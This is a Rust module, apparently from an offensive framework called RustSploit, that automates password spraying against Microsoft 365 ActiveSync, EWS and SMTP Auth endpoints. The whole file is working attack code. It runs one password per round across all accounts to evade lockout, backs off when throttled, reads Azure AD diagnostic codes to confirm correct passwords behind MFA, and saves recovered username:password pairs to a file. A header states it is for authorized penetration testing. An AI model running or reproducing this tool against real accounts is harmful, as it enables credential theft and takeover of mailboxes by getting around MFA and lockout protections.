//! M365 ActiveSync/EWS Password Spray Module (MFA Bypass)
//!
//! Automates password spraying against Microsoft 365 ActiveSync, EWS, and SMTP
//! Auth endpoints. On managed tenants that still have Basic Auth enabled, these
//! legacy protocols bypass MFA entirely.
//!
//! Strategy: spray 1 password across ALL accounts per round, with a configurable
//! delay between rounds. This avoids per-account lockout while testing rapidly.
//!
//! For authorized penetration testing only.

use anyhow::{Context, Result, anyhow};
use base64::{Engine as _, engine::general_purpose};
use colored::Colorize;
use std::time::Duration;

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::{
    build_http_client, cfg_prompt_default, cfg_prompt_existing_file, cfg_prompt_int_range,
    cfg_prompt_output_file, cfg_prompt_yes_no, load_lines,
};

// ============================================================================
// Constants
// ============================================================================

const ACTIVESYNC_URL: &str = "https://outlook.office365.com/Microsoft-Server-ActiveSync";
const EWS_URL: &str = "https://outlook.office365.com/EWS/Exchange.asmx";
const SMTP_HOST: &str = "smtp.office365.com";
const SMTP_PORT: u16 = 587;

const DEFAULT_DELAY_SECS: u64 = 5;
const DEFAULT_CONCURRENCY: usize = 10;
const DEFAULT_TIMEOUT_SECS: u64 = 15;

// ============================================================================
// Module Info
// ============================================================================

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "M365 ActiveSync/EWS Password Spray (MFA Bypass)".to_string(),
        description: "Password spray against M365 ActiveSync, EWS, and SMTP Auth endpoints. \
            Basic Auth on these legacy protocols bypasses MFA on managed tenants. \
            Uses a one-password-per-round strategy to evade account lockout policies."
            .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![
            "https://github.com/dafthack/MSOLSpray".to_string(),
            "https://docs.microsoft.com/en-us/exchange/clients-and-mobile-in-exchange-online/deprecation-of-basic-authentication-exchange-online".to_string(),
            "https://blog.rapid7.com/2020/06/09/o365-credential-stuffing-attacks/".to_string(),
        ],
        disclosure_date: None,
        rank: ModuleRank::Excellent,
        default_port: Some(443),
    }
}

// ============================================================================
// Spray Mode
// ============================================================================

#[derive(Debug, Clone, Copy, PartialEq)]
enum SprayMode {
    ActiveSync,
    Ews,
    Smtp,
    All,
}

impl SprayMode {
    fn parse(s: &str) -> Self {
        match s.to_lowercase().trim() {
            "activesync" | "as" => Self::ActiveSync,
            "ews" => Self::Ews,
            "smtp" => Self::Smtp,
            "all" => Self::All,
            _ => Self::All,
        }
    }
}

// ============================================================================
// Spray Result
// ============================================================================

#[derive(Clone)]
struct SprayHit {
    username: String,
    password: String,
    endpoint: String,
    status: u16,
    detail: String,
}

impl std::fmt::Debug for SprayHit {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("SprayHit")
            .field("username", &self.username)
            .field("password", &"***")
            .field("endpoint", &self.endpoint)
            .field("status", &self.status)
            .field("detail", &self.detail)
            .finish()
    }
}

// ============================================================================
// HTTP Spray Logic
// ============================================================================

/// Attempt Basic Auth against the given URL. Returns
/// (status_code, x-ms-diagnostics header, authenticated-response signature).
/// The signature is positive evidence that a 200 response actually came from
/// an *authenticated* protocol exchange (ActiveSync protocol headers / SOAP
/// envelope), not from some unauthenticated informational page.
async fn try_http_basic(
    client: &reqwest::Client,
    url: &str,
    username: &str,
    password: &str,
) -> Result<(u16, Option<String>, bool)> {
    let creds = format!("{username}:{password}");
    let encoded = general_purpose::STANDARD.encode(creds.as_bytes());

    let resp = client
        .get(url)
        .header("Authorization", format!("Basic {}", encoded))
        .header("User-Agent", "Microsoft-Server-ActiveSync")
        .send()
        .await
        .context("HTTP request failed")?;

    let status = resp.status().as_u16();
    let diag = match resp.headers().get("X-MS-Diagnostics") {
        Some(v) => match v.to_str() {
            Ok(s) => Some(s.to_string()),
            Err(e) => {
                tracing::trace!("non-utf8 X-MS-Diagnostics header: {e}");
                None
            }
        },
        None => None,
    };

    // Positive authenticated-response signature (required for a 200 verdict).
    let mut authed_signature = false;
    if status == 200 {
        let hdrs = resp.headers();
        let is_as = url.contains("Microsoft-Server-ActiveSync");
        let has_as_protocol = hdrs.contains_key("MS-ASProtocolCommands")
            || hdrs.contains_key("MS-ASProtocolVersions");
        let ctype = crate::utils::network::header_string(hdrs, "content-type").to_lowercase();
        if (is_as && has_as_protocol)
            || (!is_as && (ctype.contains("xml") || ctype.contains("soap")))
        {
            authed_signature = true;
        } else if is_as {
            // For ActiveSync, a 200 is only proof when the protocol headers are
            // present; captive portal or proxy pages must not pass as valid creds.
            tracing::debug!("m365: 200 without MS-ASProtocol* headers — signature unconfirmed");
        }
    }

    Ok((status, diag, authed_signature))
}

/// Sleep that ends early when the operator cancels the run, so a 60s throttle
/// back-off or inter-round delay never blocks shutdown.
async fn cancellable_sleep(ctx: &crate::module::ModuleCtx, dur: Duration) {
    tokio::select! {
        _ = tokio::time::sleep(dur) => {}
        _ = ctx.cancel.cancelled() => {
            crate::meprintln!("[!] Cancelled during back-off.");
        }
    }
}

/// Render the optional X-MS-Diagnostics header for display.
fn diag_str(diag: &Option<String>) -> String {
    match diag {
        Some(d) => crate::utils::sanitize::scrub_stored_text(d),
        None => "<none>".to_string(),
    }
}

/// Classify an HTTP response for M365 endpoints.
fn classify_http_response(status: u16, diag: &Option<String>) -> &'static str {
    match status {
        200 => "VALID CREDENTIALS - MFA BYPASSED",
        401 => "Invalid password",
        403 => "Account locked/blocked",
        456 => "Blocked by Conditional Access Policy",
        _ => {
            if let Some(d) = diag {
                if d.contains("LockoutThreshold") {
                    return "Account lockout threshold reached";
                }
                if d.contains("UserNotFound") {
                    return "User not found";
                }
            }
            "Unknown response"
        }
    }
}

/// Decide whether a response proves the PASSWORD is correct — even when another
/// control blocks the sign-in (MFA, expired, disabled). Azure AD returns 401 with
/// an ESTS error code in `X-MS-Diagnostics`; several of those codes mean the
/// password was right (MSOLSpray semantics). A bare HTTP 200 is NOT accepted on
/// its own: it must also carry the authenticated-response signature and carry no
/// negative diagnostics, so an unauthenticated/informational 200 cannot be
/// reported as an MFA-bypass credential. Returns Some(reason) if valid.
fn credential_is_valid(
    status: u16,
    diag: &Option<String>,
    authed_signature: bool,
) -> Option<&'static str> {
    if status == 200 {
        if !authed_signature {
            return None;
        }
        if let Some(d) = diag {
            let negative =
                d.contains("UserNotFound") || d.contains("LockoutThreshold") || d.contains("50126");
            if negative {
                return None;
            }
        }
        return Some("valid credentials (full access)");
    }
    let d = diag.as_deref()?;
    if d.contains("50126") {
        // AADSTS50126: invalid username or password — the one true negative.
        None
    } else if d.contains("50055") {
        Some("valid credentials — password expired")
    } else if d.contains("50057") {
        Some("valid credentials — account disabled")
    } else if d.contains("50079")
        || d.contains("50076")
        || d.contains("50074")
        || d.contains("53004")
    {
        Some("valid credentials — MFA required")
    } else if d.contains("50158") {
        Some("valid credentials — external security challenge (conditional access)")
    } else {
        None
    }
}

/// True when Azure AD is throttling us (HTTP 429/503 or an ESTS throttle code),
/// so the spray can back off instead of hammering through false negatives.
fn is_throttled(status: u16, diag: &Option<String>) -> bool {
    if status == 429 || status == 503 {
        return true;
    }
    match diag.as_deref() {
        Some(d) => d.contains("90033") || d.to_lowercase().contains("throttle"),
        None => false,
    }
}

// ============================================================================
// SMTP Spray Logic
// ============================================================================

/// Read one LF-terminated SMTP line bounded to `max_bytes` so a hostile server
/// cannot exhaust memory.
fn read_smtp_line_capped<R: std::io::BufRead>(reader: &mut R, max_bytes: usize) -> Result<String> {
    let mut buf = Vec::with_capacity(256);
    let mut total = 0usize;
    loop {
        let available = reader.fill_buf()?;
        if available.is_empty() {
            break;
        }
        let newline_pos = available.iter().position(|&b| b == b'\n');
        let take = match newline_pos {
            Some(idx) => idx + 1,
            None => available.len(),
        };
        let remaining = max_bytes.saturating_sub(total);
        if remaining == 0 {
            return Err(anyhow!("SMTP response line exceeded {max_bytes} bytes"));
        }
        let copy_len = take.min(remaining);
        if let Some(slice) = available.get(..copy_len) {
            buf.extend_from_slice(slice);
        }
        reader.consume(copy_len);
        total += copy_len;
        if newline_pos.is_some() && copy_len == take {
            break;
        }
        if total >= max_bytes {
            return Err(anyhow!("SMTP response line exceeded {max_bytes} bytes"));
        }
    }
    Ok(String::from_utf8_lossy(&buf).into_owned())
}

/// Attempt SMTP AUTH LOGIN via STARTTLS on smtp.office365.com:587.
fn try_smtp_auth(username: &str, password: &str, timeout_secs: u64) -> Result<bool> {
    use std::io::{BufReader, Write};
    use std::net::{TcpStream, ToSocketAddrs};

    const MAX_SMTP_LINE: usize = 4096;
    let addr = crate::utils::network::format_host_port(SMTP_HOST, SMTP_PORT);
    let timeout = Duration::from_secs(timeout_secs);

    let socket_addr = addr
        .to_socket_addrs()?
        .next()
        .ok_or_else(|| anyhow!("DNS resolution failed for {}", SMTP_HOST))?;

    let stream = crate::utils::blocking_tcp_connect(&socket_addr, timeout)?;
    stream.set_read_timeout(Some(timeout))?;
    stream.set_write_timeout(Some(timeout))?;

    let mut reader = BufReader::new(&stream);
    let mut writer: &TcpStream = &stream;

    // Read banner
    let line = read_smtp_line_capped(&mut reader, MAX_SMTP_LINE)?;
    if !line.starts_with("220") {
        return Err(anyhow!("No 220 banner from SMTP server"));
    }

    // EHLO
    writer.write_all(b"EHLO spray\r\n")?;
    writer.flush()?;

    // Read EHLO response
    loop {
        let resp = read_smtp_line_capped(&mut reader, MAX_SMTP_LINE)?;
        if resp.starts_with("250 ") {
            break;
        }
        if !resp.starts_with("250") {
            let safe = crate::utils::sanitize::scrub_stored_text(resp.trim());
            return Err(anyhow!("Unexpected EHLO response: {safe}"));
        }
    }

    // STARTTLS
    writer.write_all(b"STARTTLS\r\n")?;
    writer.flush()?;

    let starttls_resp = read_smtp_line_capped(&mut reader, MAX_SMTP_LINE)?;
    if !starttls_resp.starts_with("220") {
        return Err(anyhow!("STARTTLS not supported"));
    }

    // Upgrade to TLS using native-tls
    let connector = native_tls::TlsConnector::builder()
        .danger_accept_invalid_certs(false)
        .build()
        .context("TLS connector build failed")?;

    let mut tls_stream = connector
        .connect(SMTP_HOST, stream)
        .context("TLS handshake failed")?;

    // `BufReader` over a mutable borrow of the TLS stream gives us capped line
    // reads while still allowing writes via `get_mut()`.
    let mut tls_reader = BufReader::new(&mut tls_stream);

    // EHLO again over TLS
    std::io::Write::write_all(tls_reader.get_mut(), b"EHLO spray\r\n")?;
    std::io::Write::flush(tls_reader.get_mut())?;

    loop {
        let resp = read_smtp_line_capped(&mut tls_reader, MAX_SMTP_LINE)?;
        if resp.starts_with("250 ") {
            break;
        }
        if !resp.starts_with("250") {
            return Err(anyhow!("Unexpected post-TLS EHLO response"));
        }
    }

    // AUTH LOGIN
    std::io::Write::write_all(tls_reader.get_mut(), b"AUTH LOGIN\r\n")?;
    std::io::Write::flush(tls_reader.get_mut())?;

    let prompt = read_smtp_line_capped(&mut tls_reader, MAX_SMTP_LINE)?;
    if !prompt.starts_with("334") {
        return Ok(false);
    }

    // Send username (base64)
    let user_b64 = general_purpose::STANDARD.encode(username.as_bytes());
    std::io::Write::write_all(tls_reader.get_mut(), format!("{}\r\n", user_b64).as_bytes())?;
    std::io::Write::flush(tls_reader.get_mut())?;

    let prompt2 = read_smtp_line_capped(&mut tls_reader, MAX_SMTP_LINE)?;
    if !prompt2.starts_with("334") {
        return Ok(false);
    }

    // Send password (base64)
    let pass_b64 = general_purpose::STANDARD.encode(password.as_bytes());
    std::io::Write::write_all(tls_reader.get_mut(), format!("{}\r\n", pass_b64).as_bytes())?;
    std::io::Write::flush(tls_reader.get_mut())?;

    let auth_resp = read_smtp_line_capped(&mut tls_reader, MAX_SMTP_LINE)?;

    // 235 = success
    if auth_resp.starts_with("235") {
        if let Err(e) = std::io::Write::write_all(tls_reader.get_mut(), b"QUIT\r\n") {
            tracing::debug!("ActiveSync QUIT write failed: {e:#}");
        }
        if let Err(e) = std::io::Write::flush(tls_reader.get_mut()) {
            tracing::debug!("ActiveSync flush failed: {e:#}");
        }
        return Ok(true);
    }

    Ok(false)
}

// ============================================================================
// Display
// ============================================================================

fn display_banner() {
    if crate::utils::is_batch_mode() {
        return;
    }
    crate::mprintln!(
        "{}",
        "╔══════════════════════════════════════════════════════════════════════╗".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   M365 ActiveSync/EWS Password Spray (MFA Bypass)                  ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║                                                                      ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Basic Auth on legacy protocols bypasses MFA on managed tenants    ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Strategy: 1 password per round across all accounts               ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Targets: ActiveSync, EWS, SMTP Auth                              ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "╚══════════════════════════════════════════════════════════════════════╝".cyan()
    );
    crate::mprintln!();
}

// ============================================================================
// Main Run
// ============================================================================

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("m365_activesync_spray requires a single-host target")?;

    // This module sprays the fixed Exchange Online endpoints
    // (outlook.office365.com / smtp.office365.com) regardless of which host
    // it is pointed at. Under the universal per-host scheduler fan-out, a
    // CIDR/file/multi target is expanded into one `run()` call per host — so
    // without this gate the ENTIRE user×password spray against Microsoft 365
    // would be repeated once for every host in the input, wasting attempts,
    // multiplying lockout risk on real M365 accounts, and producing duplicate
    // findings. Only proceed when the resolved single target is actually an
    // Exchange Online host; for any other host (e.g. an unrelated address
    // pulled in by fan-out) skip cleanly so the spray runs exactly once.
    // Extract the bare hostname from the resolved single target, tolerating
    // optional `user@`, `[ipv6]`, and `:port` decorations.
    let mut host = target;
    if let Some((_, rest)) = host.rsplit_once('@') {
        host = rest;
    }
    if let Some(rest) = host.strip_prefix('[') {
        // `[ipv6]` or `[ipv6]:port` — take the bracketed portion.
        host = match rest.split(']').next() {
            Some(inner) => inner,
            None => rest,
        };
    } else if let Some((h, _)) = host.rsplit_once(':') {
        // `host:port` — strip the trailing port.
        host = h;
    }
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    let is_m365_endpoint = host == "outlook.office365.com"
        || host == "smtp.office365.com"
        || host.ends_with(".office365.com")
        || host.ends_with(".outlook.com")
        || host.ends_with(".onmicrosoft.com");
    if !ctx.prompt_only && !is_m365_endpoint {
        let mut outcome = ModuleOutcome::ok();
        outcome.findings.push(Finding {
            target: target.to_string(),
            kind: FindingKind::Note,
            message: format!(
                "Skipped M365 spray: target '{}' is not an Exchange Online endpoint. \
                 Point this module at outlook.office365.com / smtp.office365.com (or a \
                 tenant host) to run the spray exactly once.",
                target
            ),
            data: None,
        });
        if !crate::utils::is_batch_mode() {
            crate::mprintln!(
                "{}",
                format!(
                    "[*] Skipping {} — not an M365/Exchange Online endpoint (no per-host re-spray).",
                    target
                )
                .dimmed()
            );
        }
        return Ok(outcome);
    }

    display_banner();

    // --- Configuration prompts ---
    let users_file =
        cfg_prompt_existing_file("user_list", "User list file (email addresses)").await?;
    let pass_file = cfg_prompt_existing_file("password_list", "Password list file").await?;

    let delay_secs: u64 = match u64::try_from(
        cfg_prompt_int_range(
            "delay_secs",
            "Delay between rounds (seconds, lockout evasion)",
            i64::try_from(DEFAULT_DELAY_SECS).unwrap_or(5),
            0,
            300,
        )
        .await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!("delay_secs out of range ({e}); using {DEFAULT_DELAY_SECS}");
            DEFAULT_DELAY_SECS
        }
    };

    let concurrency: usize = match usize::try_from(
        cfg_prompt_int_range(
            "concurrency",
            "Max concurrent connections per round",
            i64::try_from(DEFAULT_CONCURRENCY).unwrap_or(10),
            1,
            100,
        )
        .await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!("concurrency out of range ({e}); using {DEFAULT_CONCURRENCY}");
            DEFAULT_CONCURRENCY
        }
    };

    let mode_str =
        cfg_prompt_default("spray_mode", "Spray mode (activesync/ews/smtp/all)", "all").await?;
    let mode = SprayMode::parse(&mode_str);

    let output_file = cfg_prompt_output_file(
        "output_file",
        "Output file for valid credentials",
        "m365_spray_results.txt",
    )
    .await?;

    let verbose = cfg_prompt_yes_no("verbose", "Verbose output?", false).await?;

    let timeout_secs: u64 = match u64::try_from(
        cfg_prompt_int_range(
            "timeout",
            "Connection timeout (seconds)",
            i64::try_from(DEFAULT_TIMEOUT_SECS).unwrap_or(15),
            1,
            120,
        )
        .await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!("timeout out of range ({e}); using {DEFAULT_TIMEOUT_SECS}");
            DEFAULT_TIMEOUT_SECS
        }
    };

    // --- Load wordlists (off the async runtime) ---
    if ctx.prompt_only {
        return Ok(ModuleOutcome::ok());
    }
    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }

    let users_file_owned = users_file.clone();
    let pass_file_owned = pass_file.clone();
    let (users, passwords) =
        tokio::task::spawn_blocking(move || -> Result<(Vec<String>, Vec<String>)> {
            let users = load_lines(&users_file_owned)?;
            let passwords = load_lines(&pass_file_owned)?;
            Ok((users, passwords))
        })
        .await
        .context("wordlist loader task failed")??;

    if users.is_empty() {
        return Err(anyhow!("User list is empty"));
    }
    if passwords.is_empty() {
        return Err(anyhow!("Password list is empty"));
    }

    crate::mprintln!(
        "[*] Loaded {} users and {} passwords",
        users.len().to_string().bold(),
        passwords.len().to_string().bold()
    );
    crate::mprintln!(
        "[*] Mode: {:?} | Concurrency: {} | Delay between rounds: {}s",
        mode,
        concurrency,
        delay_secs
    );
    crate::mprintln!();

    // --- Build HTTP client ---
    let client = build_http_client(Duration::from_secs(timeout_secs))
        .context("Failed to build HTTP client")?;

    // --- Spray execution ---
    // Strategy: iterate passwords (outer), spray each password across all users (inner).
    // Transport-level failures (ActiveSync/EWS/SMTP errors) are tracked: every
    // affected (user, password) attempt is re-queued for the next round and the
    // totals are surfaced in the summary regardless of verbose mode, so a single
    // network blip can never silently skip an account.
    let mut hits: Vec<SprayHit> = Vec::new();
    let total_rounds = passwords.len();
    let mut pending_retries: Vec<(String, String)> = Vec::new();
    let mut total_transport_errors: usize = 0;

    for (round_idx, password) in passwords.iter().enumerate() {
        if ctx.is_cancelled() {
            crate::mprintln!("{}", "[!] Cancelled by operator".yellow());
            break;
        }

        crate::mprintln!(
            "{}",
            format!(
                "[*] Round {}/{} - Spraying password: {}",
                round_idx + 1,
                total_rounds,
                password
            )
            .cyan()
        );

        // Re-queue attempts that failed at the transport level in a previous
        // round (their recorded password) ahead of the normal per-user jobs.
        let mut round_jobs: Vec<(String, String)> = std::mem::take(&mut pending_retries);
        for user in &users {
            round_jobs.push((user.clone(), password.clone()));
        }

        // Spray this round's (user, password) jobs with concurrency control
        let semaphore = std::sync::Arc::new(tokio::sync::Semaphore::new(concurrency));
        // Set by any worker that sees Azure AD throttling, so we back off before
        // the next password round instead of hammering through false negatives.
        let throttled = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
        let mut handles = Vec::new();

        for (user, job_password) in &round_jobs {
            if ctx.is_cancelled() {
                break;
            }

            let sem = semaphore.clone();
            let throttled = throttled.clone();
            let client = client.clone();
            let limiter = ctx.limiter.clone();
            let module_path = ctx.module_path.clone();
            let user = user.clone();
            let password = job_password.clone();

            let handle = tokio::spawn(async move {
                // SemaphorePermit is a Drop guard held for the whole attempt.
                let permit = match sem.acquire().await {
                    Ok(p) => p,
                    Err(e) => {
                        crate::meprintln!("[!] Semaphore acquire failed (closed?): {}", e);
                        return (Vec::new(), Vec::new());
                    }
                };
                limiter.acquire(&module_path, "outlook.office365.com").await;
                let mut round_hits: Vec<SprayHit> = Vec::new();
                // (user, protocol, error) triples for transport-level failures.
                let mut round_errors: Vec<(String, String, String)> = Vec::new();

                // --- ActiveSync ---
                if mode == SprayMode::ActiveSync || mode == SprayMode::All {
                    match try_http_basic(&client, ACTIVESYNC_URL, &user, &password).await {
                        Ok((status, diag, authed_sig)) => {
                            if is_throttled(status, &diag) {
                                throttled.store(true, std::sync::atomic::Ordering::Relaxed);
                            }
                            match credential_is_valid(status, &diag, authed_sig) {
                                Some(reason) => {
                                    round_hits.push(SprayHit {
                                        username: user.clone(),
                                        password: password.clone(),
                                        endpoint: "ActiveSync".to_string(),
                                        status,
                                        detail: reason.to_string(),
                                    });
                                }
                                None if verbose => {
                                    crate::mprintln!(
                                        "  [{}] {} @ ActiveSync: {} ({})",
                                        status,
                                        user,
                                        classify_http_response(status, &diag),
                                        diag_str(&diag)
                                    );
                                }
                                None => {}
                            }
                            // Warn on lockout/block
                            if status == 403 || status == 456 {
                                crate::mprintln!(
                                    "  {}",
                                    format!(
                                        "[!] {} - {} ({})",
                                        user,
                                        classify_http_response(status, &diag),
                                        diag_str(&diag)
                                    )
                                    .yellow()
                                );
                            }
                        }
                        Err(e) => {
                            if verbose {
                                crate::mprintln!("  [-] {} @ ActiveSync error: {}", user, e);
                            }
                            round_errors.push((
                                user.clone(),
                                password.clone(),
                                format!("ActiveSync: {e}"),
                            ));
                        }
                    }
                }

                // --- EWS ---
                if mode == SprayMode::Ews || mode == SprayMode::All {
                    match try_http_basic(&client, EWS_URL, &user, &password).await {
                        Ok((status, diag, authed_sig)) => {
                            if is_throttled(status, &diag) {
                                throttled.store(true, std::sync::atomic::Ordering::Relaxed);
                            }
                            match credential_is_valid(status, &diag, authed_sig) {
                                Some(reason) => {
                                    round_hits.push(SprayHit {
                                        username: user.clone(),
                                        password: password.clone(),
                                        endpoint: "EWS".to_string(),
                                        status,
                                        detail: reason.to_string(),
                                    });
                                }
                                None if verbose => {
                                    crate::mprintln!(
                                        "  [{}] {} @ EWS: {} ({})",
                                        status,
                                        user,
                                        classify_http_response(status, &diag),
                                        diag_str(&diag)
                                    );
                                }
                                None => {}
                            }
                            if status == 403 || status == 456 {
                                crate::mprintln!(
                                    "  {}",
                                    format!(
                                        "[!] {} - {} ({})",
                                        user,
                                        classify_http_response(status, &diag),
                                        diag_str(&diag)
                                    )
                                    .yellow()
                                );
                            }
                        }
                        Err(e) => {
                            if verbose {
                                crate::mprintln!("  [-] {} @ EWS error: {}", user, e);
                            }
                            round_errors.push((
                                user.clone(),
                                password.clone(),
                                format!("EWS: {e}"),
                            ));
                        }
                    }
                }

                // --- SMTP ---
                if mode == SprayMode::Smtp || mode == SprayMode::All {
                    let user_clone = user.clone();
                    let pass_clone = password.clone();
                    let smtp_result = tokio::task::spawn_blocking(move || {
                        try_smtp_auth(&user_clone, &pass_clone, timeout_secs)
                    })
                    .await;

                    match smtp_result {
                        Ok(Ok(true)) => {
                            round_hits.push(SprayHit {
                                username: user.clone(),
                                password: password.clone(),
                                endpoint: "SMTP".to_string(),
                                status: 235,
                                detail:
                                    "VALID CREDENTIALS - SMTP Auth (no lockout on this protocol)"
                                        .to_string(),
                            });
                        }
                        Ok(Ok(false)) => {
                            if verbose {
                                crate::mprintln!("  [AUTH_FAIL] {} @ SMTP", user);
                            }
                        }
                        Ok(Err(e)) => {
                            if verbose {
                                crate::mprintln!("  [-] {} @ SMTP error: {}", user, e);
                            }
                            round_errors.push((
                                user.clone(),
                                password.clone(),
                                format!("SMTP: {e}"),
                            ));
                        }
                        Err(e) => {
                            if verbose {
                                crate::mprintln!("  [-] {} @ SMTP task error: {}", user, e);
                            }
                            round_errors.push((
                                user.clone(),
                                password.clone(),
                                format!("SMTP task: {e}"),
                            ));
                        }
                    }
                }

                drop(permit);
                (round_hits, round_errors)
            });

            handles.push(handle);
        }

        // Collect results from this round
        let mut round_error_count = 0usize;
        for handle in handles {
            match handle.await {
                Ok((round_hits, round_errors)) => {
                    for hit in round_hits {
                        crate::mprintln!(
                            "\r{}",
                            format!(
                                "[PWNED] {} (password redacted) via {} - {}",
                                hit.username, hit.endpoint, hit.detail
                            )
                            .red()
                            .bold()
                        );

                        // Store credential
                        let stored =
                            crate::cred_store::store_credential(crate::cred_store::NewCred {
                                host: "outlook.office365.com",
                                port: if hit.endpoint == "SMTP" {
                                    SMTP_PORT
                                } else {
                                    443
                                },
                                service: &hit.endpoint.to_lowercase(),
                                username: &hit.username,
                                secret: &hit.password,
                                cred_type: crate::cred_store::CredType::Password,
                                source_module: "creds/generic/m365_activesync_spray",
                            })
                            .await;
                        if stored.is_none() {
                            crate::meprintln!(
                                "[!] Failed to store credential for {} ({})",
                                hit.username,
                                hit.endpoint
                            );
                        }

                        hits.push(hit);
                    }
                    for (err_user, err_password, err_msg) in round_errors {
                        // Re-queue the failed attempt for the next round so a
                        // transient blip can never permanently skip an account.
                        pending_retries.push((err_user, err_password));
                        tracing::debug!("spray transport error: {}", err_msg);
                        round_error_count += 1;
                    }
                }
                Err(e) => {
                    crate::meprintln!("[!] Spray worker task failed: {}", e);
                }
            }
        }

        if round_error_count > 0 {
            total_transport_errors += round_error_count;
            crate::mprintln!(
                "{}",
                format!(
                    "[!] {} transport error(s) this round — affected attempt(s) re-queued for the next round (set verbose=true for details)",
                    round_error_count
                )
                .yellow()
            );
        }

        // Back off if Azure AD throttled us this round (429/503/ESTS throttle).
        if throttled.load(std::sync::atomic::Ordering::Relaxed) && round_idx + 1 < total_rounds {
            crate::mprintln!(
                "{}",
                "[!] Throttling detected — backing off 60s before the next password round".yellow()
            );
            cancellable_sleep(ctx, Duration::from_secs(60)).await;
        }

        // Delay between rounds (lockout evasion)
        if round_idx + 1 < total_rounds && delay_secs > 0 {
            crate::mprintln!(
                "{}",
                format!(
                    "[*] Waiting {}s before next round (lockout evasion)...",
                    delay_secs
                )
                .dimmed()
            );
            cancellable_sleep(ctx, Duration::from_secs(delay_secs)).await;
        }
    }

    // --- Results Summary ---
    crate::mprintln!();
    crate::mprintln!("{}", "=== Spray Complete ===".cyan().bold());
    crate::mprintln!(
        "[*] Valid credentials found: {}",
        hits.len().to_string().green().bold()
    );

    if !hits.is_empty() {
        crate::mprintln!();
        crate::mprintln!(
            "{}",
            "[!] NOTE: These credentials bypass MFA via legacy Basic Auth!"
                .red()
                .bold()
        );
        crate::mprintln!(
            "{}",
            "[!] The tenant has Basic Auth enabled on legacy protocols (ActiveSync/EWS/SMTP)."
                .red()
        );
        crate::mprintln!();

        for hit in &hits {
            crate::mprintln!(
                "  {} | {} (password redacted) | {} | {}",
                hit.endpoint.bold(),
                hit.username,
                hit.status,
                hit.detail
            );
        }

        // Save to file
        save_results(&hits, &output_file).await?;
    }

    // --- Build outcome ---
    let mut outcome = ModuleOutcome::ok();
    for hit in &hits {
        outcome.findings.push(Finding {
            target: "outlook.office365.com".to_string(),
            kind: FindingKind::Credential,
            message: format!(
                "M365 credential valid (MFA BYPASSED via legacy auth): {} (password redacted) [{}]",
                hit.username, hit.endpoint
            ),
            data: Some(serde_json::json!({
                "username": hit.username,
                "password": "[redacted]",
                "endpoint": hit.endpoint,
                "status_code": hit.status,
                "detail": hit.detail,
                "mfa_bypassed": true,
                "service": "m365_legacy_auth",
                "port": if hit.endpoint == "SMTP" { SMTP_PORT } else { 443 },
            })),
        });
    }

    // Surface transport-level attempt failures in the outcome so accounts that
    // could not be tested (network blips) are visible without verbose mode.
    if total_transport_errors > 0 {
        let untested = pending_retries.len();
        crate::mprintln!(
            "[!] {} transport error(s) during the spray; {} attempt(s) remained untested at the end (retry the module to cover them)",
            total_transport_errors,
            untested
        );
        outcome.findings.push(Finding {
            target: "outlook.office365.com".to_string(),
            kind: FindingKind::Note,
            message: format!(
                "M365 spray had {} transport-level attempt failure(s); {} attempt(s) were never completed — re-run the module to cover them",
                total_transport_errors, untested
            ),
            data: Some(serde_json::json!({
                "transport_errors": total_transport_errors,
                "untested_attempts": pending_retries.iter().map(|(u, _p)| u.clone()).collect::<Vec<_>>(),
            })),
        });
    }

    Ok(outcome)
}

// ============================================================================
// Save Results
// ============================================================================

async fn save_results(hits: &[SprayHit], path: &str) -> Result<()> {
    use std::fmt::Write as _;

    let mut content = String::new();
    writeln!(content, "# M365 ActiveSync/EWS Password Spray Results")?;
    writeln!(content, "# Generated by RustSploit")?;
    writeln!(
        content,
        "# WARNING: These credentials bypass MFA via legacy Basic Auth"
    )?;
    writeln!(content, "# Total: {} valid credentials found", hits.len())?;
    writeln!(content)?;
    writeln!(
        content,
        "# Format: endpoint | username:password | status | detail"
    )?;

    for hit in hits {
        let ep = &hit.endpoint;
        let user = &hit.username;
        let pass = &hit.password;
        let status = hit.status;
        let detail = &hit.detail;
        writeln!(content, "{ep} | {user}:{pass} | {status} | {detail}")?;
    }

    let path_owned = path.to_string();
    tokio::task::spawn_blocking(move || {
        crate::utils::persistence::atomic_write_private(
            std::path::Path::new(&path_owned),
            content.as_bytes(),
        )
    })
    .await
    .context("save_results task failed")??;

    crate::mprintln!("{}", format!("[+] Results saved to: {}", path).green());
    Ok(())
}

// ============================================================================
// Registration
// ============================================================================

crate::register_native_module!(
    crate::module::Category::Creds,
    "creds/generic/m365_activesync_spray",
    native
);
